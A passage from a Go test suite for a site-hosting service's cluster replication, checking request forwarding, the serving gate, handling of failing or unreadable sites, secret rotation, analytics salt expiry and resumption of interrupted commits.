	}{{"the unlock on the writer", w}, {"the unlock through the follower", f}} {
		served := w.intake.served.Load()
		rec := publicAt(u.n, "POST", site("private"), "/_sitebin/unlock", "password=view-secret&redirect=%2F", form)
		cookies := rec.Result().Cookies()
		if rec.Code != http.StatusSeeOther || len(cookies) != 1 {
			t.Fatalf("%s = %d, cookies %v", u.name, rec.Code, cookies)
		}
		if forwarded := w.intake.served.Load() > served; forwarded != (u.n == f) {
			t.Errorf("%s reached the writer's intake: %v", u.name, forwarded)
		}
		c := cookies[0]
		for _, at := range []*testNode{w, f} {
			if a := authzAt(at, authzReq(site("private"), "/", map[string]string{"Cookie": c.Name + "=" + c.Value})); a.Status != 200 {
				t.Errorf("the cookie of %s on %s: authz = %+v, want 200", u.name, at.node.Self().Name, a)
			}
		}
	}

	// 4. Every other route a follower answers itself: the same answer on
	// both nodes. (The local /_sitebin/ keys of httpapi's publicRoutes, its
	// catch-all, and the view apex.)
	for _, r := range []struct {
		name, method, host, target, body string
		hdr                              map[string]string
		want                             int
	}{
		{"an asset", "GET", site("plain"), "/_sitebin/assets/static/app.css", "", nil, 200},
		{"embed.js", "GET", site("plain"), "/_sitebin/embed.js", "", nil, 200},
		{"qrcode.min.js", "GET", site("plain"), "/_sitebin/qrcode.min.js", "", nil, 200},
		{"altcha.js", "GET", site("plain"), "/_sitebin/altcha.js", "", nil, 200},
		{"analytics.js", "GET", site("plain"), "/_sitebin/analytics.js", "", nil, 200},
		{"the not-found page", "GET", site("plain"), "/_sitebin/not-found", "", nil, 404},
		// The beacon stays on the node it reached.
		{"the analytics beacon", "POST", site("plain"), "/_sitebin/analytics/send", "{}", map[string]string{"Content-Type": "text/plain"}, 204},
		{"the opt-out page", "GET", site("plain"), "/_sitebin/analytics/opt-out", "", nil, 200},
		{"the opt-out", "POST", site("plain"), "/_sitebin/analytics/opt-out", "action=out", map[string]string{"Content-Type": "application/x-www-form-urlencoded"}, 200},
		{"an unknown /_sitebin/ route", "GET", site("plain"), "/_sitebin/nope", "", nil, 404},
		{"embed.js on a custom domain", "GET", "example.test", "/_sitebin/embed.js", "", nil, 200},
		{"the view apex", "GET", rigView, "/", "", nil, 200},
		{"the view apex's www", "GET", "www." + rigView, "/", "", nil, 200},
		{"the view apex's security.txt", "GET", rigView, "/.well-known/security.txt", "", nil, 200},
		{"a page on the view apex", "GET", rigView, "/about", "", nil, 404},
	} {
		wr, fr := publicAt(w, r.method, r.host, r.target, r.body, r.hdr), publicAt(f, r.method, r.host, r.target, r.body, r.hdr)
		if wr.Code != r.want {
			t.Errorf("%s: the writer answers %d, want %d", r.name, wr.Code, r.want)
		}
		if wr.Code != fr.Code || wr.Header().Get("Content-Type") != fr.Header().Get("Content-Type") || !bytes.Equal(wr.Body.Bytes(), fr.Body.Bytes()) {
			t.Errorf("%s: the writer answers %d %q (%d bytes), the follower %d %q (%d bytes)", r.name,
				wr.Code, wr.Header().Get("Content-Type"), wr.Body.Len(), fr.Code, fr.Header().Get("Content-Type"), fr.Body.Len())
		}
	}

	// 5. Nothing of that wrote to the follower.
	if d := storetest.Diff(before, storetest.Take(t, f.dir, featured.SnapshotOptions())); len(d) > 0 {
		t.Errorf("the follower's data changed while it served:\n%s", strings.Join(d, "\n"))
	}

	// 6. A create is the writer's: forwarded, it lands in the writer's store
	// (and reaches the follower only by replication, after the check above).
	rec := publicAt(f, "POST", rigBase, "/api/sites", "", nil)
	var made struct {
		ID string `json:"id"`
	}
	if rec.Code != http.StatusCreated || json.Unmarshal(rec.Body.Bytes(), &made) != nil || made.ID == "" {
		t.Fatalf("a create through the follower = %d %s", rec.Code, rec.Body)
	}
	if _, err := root.Store.ByViewID(made.ID); err != nil {
		t.Errorf("the site created through the follower is not in the writer's store: %v", err)
	}
}

// A joined follower's serving switch is off: current or not, it answers the
// public and Caddy's authz with the gate's 503. Switched on at the writer,
// it answers as the writer does once its poll adopted the state.
func TestNodeNotInRotationAnswers503(t *testing.T) {
	t.Parallel()
	w, fs, root := bootCluster(t, 1)
	f := fs[0]
	waitSynced(t, w, f, 2*time.Minute)
	st, err := w.node.State()
	if err != nil {
		t.Fatal(err)
	}
	if e, ok := st.Node(f.node.Self().NodeID); !ok || e.Serving {
		t.Fatalf("the joined node in the writer's state: %+v", e)
	}
	waitFor(t, time.Minute, "the follower serving-current", f.node.ServingCurrent)
	if f.node.InRotation() {
		t.Fatal("a follower with its switch off is in rotation")
	}
	host := root.Sites["plain"].ViewID + "." + rigView
	rec := httptest.NewRecorder()
	f.internal.ServeHTTP(rec, authzReq(host, "/", nil))
	isGate503(t, "authz on a follower out of rotation", rec.Code, rec.Header())
	pub := publicAt(f, "GET", host, "/_sitebin/embed.js", "", nil)
	isGate503(t, "a site's embed.js on a follower out of rotation", pub.Code, pub.Header())

	serveOn(t, w, w)
	if err := cliServe(w.dir, io.Discard, []string{"on", f.node.Self().Name}); err != nil {
		t.Fatal(err)
	}
	if err := f.node.PollOnce(context.Background()); err != nil {
		t.Fatal(err)
	}
	waitFor(t, time.Minute, "the follower in rotation", f.node.InRotation)
	for _, r := range []struct{ host, uri string }{{host, "/"}, {root.Sites["private"].ViewID + "." + rigView, "/"}, {"example.test", "/docs/"}} {
		wa, fa := authzBoth(t, w, f, authzReq(r.host, r.uri, nil))
		if wa.Status == 503 || !reflect.DeepEqual(wa, fa) {
			t.Errorf("%s%s: the writer answers %+v, the follower %+v", r.host, r.uri, wa, fa)
		}
	}
	wp, fp := publicAt(w, "GET", host, "/_sitebin/embed.js", "", nil), publicAt(f, "GET", host, "/_sitebin/embed.js", "", nil)
	if wp.Code != 200 || fp.Code != 200 || !bytes.Equal(wp.Body.Bytes(), fp.Body.Bytes()) {
		t.Errorf("embed.js: the writer %d, the follower %d", wp.Code, fp.Code)
	}
}

// End to end: a site whose unit the follower can never apply
// costs that site and promotability, never the node's rotation. Its writer
// meta turns to garbage (and, on unix as a user other than root, its folder
// unreadable): the follower stays in rotation, leaves that one site's visitors
// to the writer, or answers the gate's 503 without it, serves the others, is
// not promotable with the unit named, and its reconciliation settles. Once
// the cause is gone, the site serves again and the node is promotable.
func TestFollowerFailingSiteCostsOnlyTheSite(t *testing.T) {
	t.Parallel()
	type cause struct {
		name string
		set  func(w *testNode, s *store.Site) (undo func())
	}
	causes := []cause{{"garbage writer meta", func(w *testNode, s *store.Site) func() {
		p := filepath.Join(s.Dir(), "meta.json")
		good, err := os.ReadFile(p)
		if err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(p, []byte(`{"id":`), 0o644); err != nil {
			t.Fatal(err)
		}
		return func() { os.WriteFile(p, good, 0o644) }
	}}}
	if runtime.GOOS != "windows" && os.Geteuid() != 0 {
		causes = append(causes, cause{"an unreadable folder", func(w *testNode, s *store.Site) func() {
			if err := os.Chmod(s.FilesDir(), 0); err != nil {
				t.Fatal(err)
			}
			return func() { os.Chmod(s.FilesDir(), 0o755) }
		}})
	}
	for _, c := range causes {
		t.Run(c.name, func(t *testing.T) {
			w, fs, root := bootCluster(t, 1, func(r *rig) {
				r.version = "1.2.3"
				r.follower = func(o *repl.FollowerOptions) { o.Reconcile = 24 * time.Hour }
			})
			f := fs[0]
			waitSynced(t, w, f, 2*time.Minute)
			serveOn(t, w, w, f)
			plain, spa := root.Sites["plain"], root.Sites["spa"]
			unit := store.SiteUnit(plain.ViewID)
			plainHost, spaHost := plain.ViewID+"."+rigView, spa.ViewID+"."+rigView
			waitFor(t, time.Minute, "the follower promotable", func() bool {
				f.node.PollOnce(context.Background())
				return f.node.Currency().Promotable
			})

			undo := c.set(w, plain)
			w.node.Journal().Mark(unit, true)
			waitFor(t, time.Minute, "the unit failing on the follower", func() bool {
				return slices.ContainsFunc(f.node.Replica().Progress().Pending, func(u repl.PendingUnit) bool { return u.Unit == unit && u.Failing != "" })
			})
			if err := f.node.Replica().ReconcileNow(context.Background()); err != nil {
				t.Fatalf("the run did not settle: %v", err)
			}
			// Past the serving lag, the node is still in rotation.
			time.Sleep(ServingLag + time.Second)
			f.node.PollOnce(context.Background())
			cur := f.node.Currency()
			if !cur.ServingCurrent || !cur.InRotation || cur.Promotable ||
				!slices.ContainsFunc(cur.Reasons, func(r string) bool { return strings.HasPrefix(r, unit+" cannot be applied") }) {
				t.Fatalf("currency with a failing site: %+v", cur)
			}
			if p := f.node.Replica().Progress(); !p.Reconciled || p.ReconcileClean {
				t.Fatalf("progress: %+v", p)
			}
			// The site is not answered from the copy that is here, but as the
			// writer answers, which cannot serve it either.
			served := w.intake.served.Load()
			fr := visit(t, f, "GET", plainHost, "/", "", navigation)
			if n := w.intake.served.Load() - served; n != 1 {
				t.Errorf("the failing site's page went to the writer %d times, want once", n)
			}
			if wr := visit(t, w, "GET", plainHost, "/", "", navigation); fr.Code != wr.Code || fr.Body.String() != wr.Body.String() || wr.Code == http.StatusOK {
				t.Errorf("the failing site on the follower = %d: %.200s\non the writer = %d: %.200s", fr.Code, fr.Body, wr.Code, wr.Body)
			}
			e := w.intake.e.Swap(nil)
			rec := visit(t, f, "GET", plainHost, "/", "", navigation)
			isGate503(t, "the failing site without the writer", rec.Code, rec.Header())
			w.intake.e.Store(e)
			// So is its unlock.
			form := map[string]string{"Content-Type": "application/x-www-form-urlencoded"}
			served = w.intake.served.Load()
			un := publicAt(f, "POST", plainHost, "/_sitebin/unlock", "password=x&redirect=%2F", form)
			if w.intake.served.Load() == served {
				t.Errorf("the failing site's unlock was not forwarded: %d", un.Code)
			}
			wun := publicAt(w, "POST", plainHost, "/_sitebin/unlock", "password=x&redirect=%2F", form)
			if un.Code != wun.Code || un.Header().Get("Location") != wun.Header().Get("Location") || un.Body.String() != wun.Body.String() {
				t.Errorf("the failing site's unlock through the follower = %d %q, on the writer %d %q",
					un.Code, un.Header().Get("Location"), wun.Code, wun.Header().Get("Location"))
			}
			if code := authzStatus(f, spaHost, "/"); code != http.StatusOK {
				t.Errorf("another site on the follower = %d", code)
			}

			undo()
			w.node.Journal().Mark(unit, true)
			waitFor(t, time.Minute, "the site served again", func() bool {
				return f.node.Serves(plain.ViewID) && authzStatus(f, plainHost, "/") == http.StatusOK
			})
			if err := f.node.Replica().ReconcileNow(context.Background()); err != nil {
				t.Fatal(err)
			}
			waitFor(t, time.Minute, "the follower promotable again", func() bool {
				f.node.PollOnce(context.Background())
				return f.node.Currency().Promotable
			})
			// The statistics of the visits above may still be on their way: they
			// keep no node from being promotable.
			waitSynced(t, w, f, time.Minute)
		})
	}
}

// quietRuns tunes a cluster for a test that runs its reconciliations
// itself: the writer walks afresh for every digests request (its cache would
// answer a walk from before the change under test), and the followers'
// periodic run stays out of the way.
func quietRuns(r *rig) {
	r.writer = func(o *repl.WriterOptions) { o.DigestTTL = time.Nanosecond }
	r.follower = func(o *repl.FollowerOptions) { o.Reconcile = 24 * time.Hour }
}

// unreadableOnWriter makes the writer's sites/<id> unreadable, as an
// operator's chmod 000 does for a quick takedown, with no journal record,
// and returns the follower's copy of the site as it was before. The folder
// is readable again at cleanup. Root reads such a folder all the same, so
// the test needs a non-root unix user.
func unreadableOnWriter(t *testing.T, w, f *testNode, id string) storetest.Snapshot {
	t.Helper()
	before := storetest.Take(t, filepath.Join(f.dir, "sites", id), storetest.Options{})
	dir := filepath.Join(w.dir, "sites", id)
	if err := os.Chmod(dir, 0); err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { os.Chmod(dir, 0o755) })
	return before
}

// requireNotServed: the follower f does not serve site id, holds its copy of
// it as it was before, has reconciled without a clean run, and names the
// site's unit among the ones it cannot apply.
func requireNotServed(t *testing.T, f *testNode, id string, before storetest.Snapshot) {
	t.Helper()
	unit := store.SiteUnit(id)
	if f.node.Serves(id) {
		t.Errorf("the follower serves a site the writer cannot read")
	}
	if d := storetest.Diff(before, storetest.Take(t, filepath.Join(f.dir, "sites", id), storetest.Options{})); len(d) > 0 {
		t.Errorf("the follower's copy of the site changed:\n%s", strings.Join(d, "\n"))
	}
	if p := f.node.Replica().Progress(); !p.Reconciled || p.ReconcileClean {
		t.Errorf("progress: reconciled %v, clean %v; want reconciled, not clean", p.Reconciled, p.ReconcileClean)
	}
	if c := f.node.Currency(); !slices.ContainsFunc(c.Reasons, func(r string) bool { return strings.HasPrefix(r, unit+" cannot be applied: ") }) {
		t.Errorf("currency does not name %s: %q", unit, c.Reasons)
	}
}

// A site folder the writer cannot read, with no journal record
// naming it, is found by the next reconciliation: the follower stops
// serving the site, deletes nothing of it, the run settles as unknown, and
// the node names the unit it cannot apply.
func TestWriterUnreadableSiteIsNotServed(t *testing.T) {
	if runtime.GOOS == "windows" || os.Geteuid() == 0 {
		t.Skip("needs a non-root unix user")
	}
	t.Parallel()
	w, fs, root := bootCluster(t, 1, quietRuns)
	f := fs[0]
	waitSynced(t, w, f, 2*time.Minute)
	id := root.Sites["plain"].ViewID
	if !f.node.Serves(id) {
		t.Fatal("the follower does not serve the site before the change")
	}
	before := unreadableOnWriter(t, w, f, id)
	ctx, cancel := context.WithTimeout(context.Background(), 2*time.Minute)
	defer cancel()
	if err := f.node.Replica().ReconcileNow(ctx); err != nil {
		t.Fatalf("the run did not settle: %v\nlog:\n%s", err, tail(f.logs.String()))
	}
	requireNotServed(t, f, id, before)
}

// The same after a follower restart across a writer restart. The
// follower's memory of a failing unit goes with the restart, and the
// writer's new boot makes the follower's start a reset: its reconciliation
// alone must find the site the writer cannot read.
func TestWriterUnreadableSiteAfterRestart(t *testing.T) {
	if runtime.GOOS == "windows" || os.Geteuid() == 0 {
		t.Skip("needs a non-root unix user")
	}
	t.Parallel()
	var rg rig
	quietRuns(&rg)
	w, fs, root := bootCluster(t, 1, quietRuns)
	f := fs[0]
	waitSynced(t, w, f, 2*time.Minute)
	id := root.Sites["plain"].ViewID
	before := unreadableOnWriter(t, w, f, id)
	f.stop()
	boot := w.node.Journal().Boot()
	w.stop()
	// The follower first: a writer that starts again asks the cluster
	// before it writes (its start check), and with every other member down
	// it would wait.
	f2 := bootNode(t, f.dir, f.addr, rg.followerOptions())
	w2 := bootNode(t, w.dir, w.addr, rg.writerOptions())
	rewire(w2, root)
	if w2.node.Journal().Boot() == boot {
		t.Fatal("the writer kept its boot id across the restart")
	}
	waitFor(t, 2*time.Minute, "the follower's start reconciliation", func() bool {
		p := f2.node.Replica().Progress()
		return p.Reconciled && p.WriterBoot == w2.node.Journal().Boot()
	})
	requireNotServed(t, f2, id, before)
}

// The core reads .secret once, at the start, so a follower
// whose replication replaces it ends, to start again with the new one (a
// rotated secret is the operator's remedy for a leak). The initial sync,
// before the core read it, ends nothing.
func TestFollowerEndsWhenTheSecretChanges(t *testing.T) {
	t.Parallel()
	w, fs, _ := bootCluster(t, 1, func(r *rig) {
		r.follower = func(o *repl.FollowerOptions) { o.Reconcile = 24 * time.Hour }
	})
	f := fs[0]
	waitSynced(t, w, f, 2*time.Minute)
	select {
	case err := <-f.node.Ended():
		t.Fatalf("the follower ended after its initial sync: %v", err)
	default:
	}
	if err := os.WriteFile(filepath.Join(w.dir, SecretFile), bytes.Repeat([]byte{9}, 32), 0o600); err != nil {
		t.Fatal(err)
	}
	w.node.Journal().Mark(store.UnitSecret, true)
	select {
	case err, ok := <-f.node.Ended():
		const want = "the cluster's secret changed; this node ends to start again"
		if !ok || err == nil || err.Error() != want {
			t.Fatalf("Ended yielded %v (open %v), want %q", err, ok, want)
		}
	case <-time.After(time.Minute):
		t.Fatalf("the follower did not end after the secret changed\nlog:\n%s", tail(f.logs.String()))
	}
	if b, err := os.ReadFile(filepath.Join(f.dir, SecretFile)); err != nil || !bytes.Equal(b, bytes.Repeat([]byte{9}, 32)) {
		t.Fatalf("the follower's .secret: %v", err)
	}
}

// The node compares the follower's
// .secret with the secret the process loaded, after every round of the
// secret unit. A commit of a new secret that fails after it put the bytes
// in place (the commit hook fails right after the files step) still ends
// the node.
func TestFollowerEndsWhenASecretCommitFailsAfterItsRename(t *testing.T) {
	t.Parallel()
	var between atomic.Pointer[func(unit, step string) error]
	w, fs, _ := bootCluster(t, 1, func(r *rig) {
		r.follower = func(o *repl.FollowerOptions) {
			o.Reconcile = 24 * time.Hour
			o.Between = func(unit, step string) error {
				if fn := between.Load(); fn != nil {
					return (*fn)(unit, step)
				}
				return nil
			}
		}
	})
	f := fs[0]
	waitSynced(t, w, f, 2*time.Minute)
	newSecret := bytes.Repeat([]byte{5}, 32)
	var once sync.Once
	var placed atomic.Bool
	fail := func(unit, step string) error {
		if unit != store.UnitSecret || step != "files" {
			return nil
		}
		var err error
		once.Do(func() {
			b, _ := os.ReadFile(filepath.Join(f.dir, SecretFile))
			placed.Store(bytes.Equal(b, newSecret))
			err = errors.New("test: the commit fails after the rename")
		})
		return err
	}
	between.Store(&fail)
	if err := os.WriteFile(filepath.Join(w.dir, SecretFile), newSecret, 0o600); err != nil {
		t.Fatal(err)
	}
	w.node.Journal().Mark(store.UnitSecret, true)
	select {
	case err, ok := <-f.node.Ended():
		const want = "the cluster's secret changed; this node ends to start again"
		if !ok || err == nil || err.Error() != want {
			t.Fatalf("Ended yielded %v (open %v), want %q", err, ok, want)
		}
	case <-time.After(time.Minute):
		t.Fatalf("the follower did not end after a secret commit failed after its rename\nlog:\n%s", tail(f.logs.String()))
	}
	if !placed.Load() {
		t.Fatal("the failed commit had not put the new secret in place: nothing was tested")
	}
}

// m2 still holds at the node: a touched .secret (a new mtime, the same
// bytes, as a restore leaves it) is applied, mtime and all, and ends
// nothing.
func TestFollowerKeepsRunningWhenTheSecretIsTouched(t *testing.T) {
	t.Parallel()
	w, fs, _ := bootCluster(t, 1, func(r *rig) {
		r.follower = func(o *repl.FollowerOptions) { o.Reconcile = 24 * time.Hour }
	})
	f := fs[0]
	waitSynced(t, w, f, 2*time.Minute)
	at := time.Now().Add(-time.Hour).Truncate(time.Second)
	if err := os.Chtimes(filepath.Join(w.dir, SecretFile), at, at); err != nil {
		t.Fatal(err)
	}
	w.node.Journal().Mark(store.UnitSecret, true)
	waitFor(t, time.Minute, "the touched secret applied on the follower", func() bool {
		fi, err := os.Stat(filepath.Join(f.dir, SecretFile))
		return err == nil && fi.ModTime().Equal(at) && !pendingUnit(f, store.UnitSecret)
	})
	select {
	case err := <-f.node.Ended():
		t.Fatalf("a touched secret ended the follower: %v", err)
	default:
	}
}

// offsetClock is time.Now moved by an offset a test changes.
type offsetClock struct{ off atomic.Int64 }

func (c *offsetClock) Now() time.Time { return time.Now().Add(time.Duration(c.off.Load())) }

// clearOfMidnight is for a test that moves a node's clock ahead by up to a
// minute: started in the last two minutes before 00:00 UTC, it waits until
// that midnight is over before it builds its nodes. A node whose clock is
// already in the next UTC day takes a salt the writer still keeps for
// expired, so its reconciliation stays unclean and a prepare is refused.
func clearOfMidnight(t *testing.T) {
	t.Helper()
	now := time.Now().UTC()
	if left := now.Truncate(24 * time.Hour).Add(24 * time.Hour).Sub(now); left < 2*time.Minute {
		t.Logf("waiting %v for 00:00 UTC to pass", left.Round(time.Second))
		time.Sleep(left + time.Second)
	}
}

// saltDates lists the salts in a data folder.
func saltDates(t *testing.T, dir string) []string {
	t.Helper()
	ents, err := os.ReadDir(filepath.Join(dir, filepath.FromSlash(analytics.SaltsDir)))
	if errors.Is(err, os.ErrNotExist) {
		return nil
	}
	if err != nil {
		t.Fatal(err)
	}
	var out []string
	for _, e := range ents {
		if !strings.HasPrefix(e.Name(), ".") {
			out = append(out, e.Name())
		}
	}
	return out
}

// A follower cut off from its writer still deletes the salts past their two
// days, and the writer it meets again never brings
// them back, though its own clock says they are young: the applier never
// writes an expired salt, so prune and reconcile cannot flap. The writer's
// own prune then changes nothing on the follower, and the reconciliation is
// clean again.
func TestCutOffFollowerPrunesExpiredSalt(t *testing.T) {
	t.Parallel()
	clock := &offsetClock{}
	w, fs, root := bootCluster(t, 1, func(r *rig) { r.fnow = clock.Now })
	f := fs[0]
	waitSynced(t, w, f, 2*time.Minute)
	synced := saltDates(t, f.dir)
	if len(synced) != 2 {
		t.Fatalf("the follower holds the salts %v, want today's and yesterday's", synced)
	}

	// 1-2. The writer stops; the follower's clock is three days on, and its
	// prune runs on its read-only salts.
	w.stop()
	clock.off.Store(int64(72 * time.Hour))
	salts := analytics.NewSalts(f.dir)
	salts.SetReadOnly(func() bool { return true })
	var removals atomic.Int32
	salts.OnChange(func() { removals.Add(1) })
	ctx, cancel := context.WithCancel(context.Background())
	pruned := make(chan struct{})
	go func() { analytics.RunPrune(ctx, salts, 10*time.Millisecond, clock.Now); close(pruned) }()
	t.Cleanup(func() { cancel(); <-pruned })
	// It reports once the files are gone, a moment after the last one.
	waitFor(t, 30*time.Second, "the cut-off follower's prune", func() bool { return len(saltDates(t, f.dir)) == 0 && removals.Load() > 0 })
	if n := removals.Load(); n != 1 {
		t.Fatalf("the prune reported %d removals, want 1", n)
	}

	// 3. The writer starts again, its clock at day 0: it holds the salts.
	w2 := bootNode(t, w.dir, w.addr, rig{}.writerOptions())
	rewire(w2, root)
	if got := saltDates(t, w.dir); !slices.Equal(got, synced) {
		t.Fatalf("the writer holds the salts %v, want %v", got, synced)
	}
	boot := w2.node.Journal().Boot()
	waitFor(t, 2*time.Minute, "the follower's reconciliation with the restarted writer", func() bool {
		p := f.node.Replica().Progress()
		return p.WriterBoot == boot && p.Reconciled && len(p.Pending) == 0
	})

	// 4. Two reconciliations deliver none of them back, and the prune finds
	// nothing left to remove. The difference is one this node never applies,
	// so neither run is clean.
	for i := range 2 {
		rctx, rcancel := context.WithTimeout(context.Background(), time.Minute)
		err := f.node.Replica().ReconcileNow(rctx)
		rcancel()
		if err != nil {
			t.Fatalf("reconciliation %d: %v", i+1, err)
		}
		if got := saltDates(t, f.dir); len(got) != 0 {
			t.Fatalf("reconciliation %d brought back the salts %v", i+1, got)
		}
		if p := f.node.Replica().Progress(); p.ReconcileClean {
			t.Fatalf("reconciliation %d is clean while the writer holds salts this node never writes", i+1)
		}
	}
	if err := salts.Prune(clock.Now()); err != nil {
		t.Fatal(err)
	}
	if n := removals.Load(); n != 1 {
		t.Fatalf("the prune found something to remove after the reconciliations (%d removals)", n)
	}

	// 5. The writer prunes once its day comes: the deletion changes nothing
	// on the follower, and the reconciliation is clean.
	before := replSnap(t, f.dir)
	wsalts := analytics.NewSalts(w.dir)
	wsalts.OnChange(func() { w2.node.Journal().Mark(store.UnitSalts, true) })
	if err := wsalts.Prune(time.Now().AddDate(0, 0, 3)); err != nil {
		t.Fatal(err)
	}
	if got := saltDates(t, w.dir); len(got) != 0 {
		t.Fatalf("the writer's prune left %v", got)
	}
	waitApplied(t, w2, f)
	if d := storetest.Diff(before, replSnap(t, f.dir)); len(d) > 0 {
		t.Fatalf("the writer's prune changed the follower:\n%s", strings.Join(d, "\n"))
	}
	rctx, rcancel := context.WithTimeout(context.Background(), time.Minute)
	defer rcancel()
	if err := f.node.Replica().ReconcileNow(rctx); err != nil {
		t.Fatal(err)
	}
	if p := f.node.Replica().Progress(); !p.ReconcileClean {
		t.Fatalf("after the writer's prune the reconciliation is not clean: %+v", p)
	}
	if d := replDiff(t, w.dir, f.dir); len(d) > 0 {
		t.Fatalf("the follower differs from the writer:\n%s", strings.Join(d, "\n"))
	}
}

// A follower whose clock passes midnight UTC drops yesterday's salt of the
// day before as it applies the salts, while its writer, whose clock has not
// passed it, still holds it: the follower is caught up all the same, as the
// product judges it (the salt is in neither digest), and the compare leaves
// the salt out. Once the writer's clock passes midnight too, its prune
// removes the salt and the two trees agree again, salts and all.
func TestCaughtUpAcrossMidnightLeavesOutExpiringSalts(t *testing.T) {
	t.Parallel()
	clock := &offsetClock{}
	w, fs, _ := bootCluster(t, 1, func(r *rig) { r.fnow = clock.Now })
	f := fs[0]
	waitSynced(t, w, f, 2*time.Minute)
	dates := saltDates(t, w.dir)
	slices.Sort(dates)
	if len(dates) != 2 || !slices.Equal(saltDates(t, f.dir), dates) {
		t.Fatalf("the writer holds the salts %v and the follower %v, want today's and yesterday's on both", dates, saltDates(t, f.dir))
	}
	day, err := time.Parse("2006-01-02", dates[1])
	if err != nil {
		t.Fatal(err)
	}
	// The follower's clock one minute past the midnight after the newest
	// salt's day: the older salt is past its life there, not on the writer.
	after := day.AddDate(0, 0, 1).Add(time.Minute)
	clock.off.Store(int64(time.Until(after)))
	if !analytics.SaltExpired(dates[0], clock.Now()) {
		t.Fatalf("the salt of %s is not past its life at the follower's clock", dates[0])
	}
	w.node.Journal().Mark(store.UnitSalts, true)
	waitApplied(t, w, f)
	if got := saltDates(t, f.dir); !slices.Equal(got, dates[1:]) {
		t.Fatalf("the follower holds the salts %v past midnight, want %v", got, dates[1:])
	}
	if got := saltDates(t, w.dir); !slices.Equal(got, dates) {
		t.Fatalf("the writer holds the salts %v before its midnight, want %v", got, dates)
	}
	if d := replDiff(t, w.dir, f.dir); len(d) != 1 || !strings.Contains(d[0], analytics.SaltsDir+"/"+dates[0]) {
		t.Fatalf("the raw trees differ by %v, want the expiring salt alone", d)
	}
	waitSynced(t, w, f, 30*time.Second)

	// The writer's clock passes midnight: its prune, as its housekeeping
	// runs it, removes the salt and marks the unit.
	wsalts := analytics.NewSalts(w.dir)
	wsalts.OnChange(func() { w.node.Journal().Mark(store.UnitSalts, true) })
	if err := wsalts.PruneDue(after); err != nil {
		t.Fatal(err)
	}
	waitApplied(t, w, f)
	if d := replDiff(t, w.dir, f.dir); len(d) > 0 {
		t.Fatalf("after the writer's prune the trees differ:\n%s", strings.Join(d, "\n"))
	}
	waitSynced(t, w, f, 30*time.Second)
}

// A commit halted after its deletions (as by a kill) is finished by the next
// start of the follower, from the plan it left staged, and the follower then
// holds exactly what the writer holds.
func TestKilledApplyResumesAcrossRestart(t *testing.T) {
	t.Parallel()
	var between atomic.Pointer[func(unit, step string) error]
	w, fs, root := bootCluster(t, 1, func(r *rig) {
		r.follower = func(o *repl.FollowerOptions) {
			o.Between = func(unit, step string) error {
				if fn := between.Load(); fn != nil {
					return (*fn)(unit, step)
				}
				return nil
			}
		}
	})
	f := fs[0]
	waitSynced(t, w, f, 2*time.Minute)

	plain := root.Sites["plain"]
	unit := store.SiteUnit(plain.ViewID)
	reached, release := make(chan struct{}), make(chan struct{})
	var first sync.Once
	errHalted := errors.New("halted after the deletions")
	halt := func(u, step string) error {
		if u != unit || step != "deletions" {
			return nil
		}
		held := false
		first.Do(func() { held = true; close(reached) })
		if held {
			<-release
		}
		return errHalted
	}
	between.Store(&halt)

	// A change with a deletion and a new meta.
	if err := root.Store.DeleteFile(plain, "a/b/c.txt"); err != nil {
		t.Fatal(err)
	}
	if err := root.Store.Update(plain, func(m *store.Meta) error { m.Name = "after the restart"; return nil }); err != nil {
		t.Fatal(err)
	}
	select {
	case <-reached:
	case <-time.After(time.Minute):
		t.Fatalf("the site's commit never reached its deletions\nlog:\n%s", tail(f.logs.String()))
	}
	// The node stops while the commit stands after its deletions; it ends
	// there, as a kill would end it.
	f.cancel()
	close(release)
	select {
	case <-f.node.Done():
	case <-time.After(time.Minute):
		t.Fatal("the follower did not stop")
	}
	if _, err := os.Lstat(filepath.Join(f.dir, "sites", plain.ViewID, "files", "a", "b", "c.txt")); !errors.Is(err, os.ErrNotExist) {
		t.Fatalf("the halted commit's deletion did not run: %v", err)
	}
	if m, ok := fileMeta(f.dir, plain.ViewID); !ok || m.Name == "after the restart" {
		t.Fatalf("the halted commit wrote its final meta: %+v", m)
	}
	plans, err := filepath.Glob(filepath.Join(f.dir, filepath.FromSlash(units.StagingDir), "*", "plan.json"))
	if err != nil || len(plans) == 0 {
		t.Fatalf("no plan was left staged: %v %v", plans, err)
	}

	// The same folder starts again, without the hook.
	between.Store(nil)
	f2 := bootNode(t, f.dir, f.addr, rig{}.followerOptions())
	if !strings.Contains(f2.logs.String(), "finished the commits a stop interrupted") {
		t.Fatalf("the start did not finish the staged commit\nlog:\n%s", tail(f2.logs.String()))
	}
	waitSynced(t, w, f2, 2*time.Minute)
}
